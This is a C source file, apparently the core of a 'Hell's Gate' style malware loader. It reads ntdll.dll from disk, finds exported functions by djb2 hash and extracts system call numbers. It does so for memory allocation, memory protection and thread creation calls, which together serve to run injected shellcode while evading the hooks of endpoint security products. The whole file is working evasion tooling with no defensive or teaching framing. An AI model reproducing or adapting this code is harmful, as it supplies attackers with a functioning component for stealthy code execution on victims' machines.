#include "hellsgate.h"

DWORD64 djb2(PBYTE str) {
    DWORD64 dwHash = 0x7734773477347734;
    INT c;
    while (c = *str++)
        dwHash = ((dwHash << 5) + dwHash) + c;
    return dwHash;
}

PVOID RvaToPtr(PBYTE pBase, DWORD dwRva) {
    PIMAGE_DOS_HEADER     pDos     = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS     pNt      = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSection = IMAGE_FIRST_SECTION(pNt);
    WORD  i;
    DWORD dwStart;
    DWORD dwEnd;

    for (i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        dwStart = pSection[i].VirtualAddress;
        dwEnd   = dwStart + pSection[i].SizeOfRawData;
        if (dwRva >= dwStart && dwRva < dwEnd)
            return (PVOID)(pBase + pSection[i].PointerToRawData + (dwRva - dwStart));
    }
    return NULL;
}

BOOL GetVxTableEntry(PVX_TABLE_ENTRY pEntry) {
    CHAR   szPath[MAX_PATH];
    HANDLE hFile;
    DWORD  dwSize;
    DWORD  dwRead;
    PBYTE  pBuf;
    PIMAGE_DOS_HEADER       pDos;
    PIMAGE_NT_HEADERS       pNt;
    PIMAGE_EXPORT_DIRECTORY pExport;
    PDWORD pNames;
    PDWORD pFuncs;
    PWORD  pOrdinals;
    DWORD  dwExportRva;
    DWORD  i;
    PCHAR  pName;
    PBYTE  pStub;

    ZeroMemory(szPath, sizeof(szPath));
    GetSystemDirectoryA(szPath, MAX_PATH);
    lstrcatA(szPath, "\\ntdll.dll");

    hFile = CreateFileA(szPath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        return FALSE;

    dwSize = GetFileSize(hFile, NULL);
    if (dwSize == INVALID_FILE_SIZE) {
        CloseHandle(hFile);
        return FALSE;
    }

    pBuf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwSize);
    if (!pBuf) {
        CloseHandle(hFile);
        return FALSE;
    }

    dwRead = 0;
    if (!ReadFile(hFile, pBuf, dwSize, &dwRead, NULL) || dwRead != dwSize) {
        HeapFree(GetProcessHeap(), 0, pBuf);
        CloseHandle(hFile);
        return FALSE;
    }
    CloseHandle(hFile);

    pDos = (PIMAGE_DOS_HEADER)pBuf;
    pNt  = (PIMAGE_NT_HEADERS)(pBuf + pDos->e_lfanew);
    dwExportRva = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;

    pExport  = (PIMAGE_EXPORT_DIRECTORY)RvaToPtr(pBuf, dwExportRva);
    if (!pExport) {
        HeapFree(GetProcessHeap(), 0, pBuf);
        return FALSE;
    }

    pNames    = (PDWORD)RvaToPtr(pBuf, pExport->AddressOfNames);
    pFuncs    = (PDWORD)RvaToPtr(pBuf, pExport->AddressOfFunctions);
    pOrdinals = (PWORD) RvaToPtr(pBuf, pExport->AddressOfNameOrdinals);

    if (!pNames || !pFuncs || !pOrdinals) {
        HeapFree(GetProcessHeap(), 0, pBuf);
        return FALSE;
    }

    for (i = 0; i < pExport->NumberOfNames; i++) {
        pName = (PCHAR)RvaToPtr(pBuf, pNames[i]);
        if (!pName)
            continue;

        if (djb2((PBYTE)pName) != pEntry->dwHash)
            continue;

        pStub = (PBYTE)RvaToPtr(pBuf, pFuncs[pOrdinals[i]]);
        if (!pStub)
            break;

        /*
         *
         *  Offset  Bytes           Instruction
         *  [0]     4C 8B D1        mov r10, rcx
         *  [3]     B8              mov eax, ...
         *  [4-5]   XX 00           <── SSN (WORD, little-endian)
         *  [6-7]   00 00
         *  [8]     0F 05           syscall
         *  [10]    C3              ret
         */
        pEntry->wSystemCall = *(PWORD)(pStub + 4);
        HeapFree(GetProcessHeap(), 0, pBuf);
        return TRUE;
    }

    HeapFree(GetProcessHeap(), 0, pBuf);
    return FALSE;
}

BOOL InitVxTable(PVX_TABLE pTable) {
    pTable->NtAllocateVirtualMemory.dwHash = djb2((PBYTE)"NtAllocateVirtualMemory");
    pTable->NtProtectVirtualMemory.dwHash  = djb2((PBYTE)"NtProtectVirtualMemory");
    pTable->NtCreateThreadEx.dwHash        = djb2((PBYTE)"NtCreateThreadEx");
    pTable->NtWaitForSingleObject.dwHash   = djb2((PBYTE)"NtWaitForSingleObject");

    if (!GetVxTableEntry(&pTable->NtAllocateVirtualMemory)) return FALSE;
    if (!GetVxTableEntry(&pTable->NtProtectVirtualMemory))  return FALSE;
    if (!GetVxTableEntry(&pTable->NtCreateThreadEx))        return FALSE;
    if (!GetVxTableEntry(&pTable->NtWaitForSingleObject))   return FALSE;

    return TRUE;
}
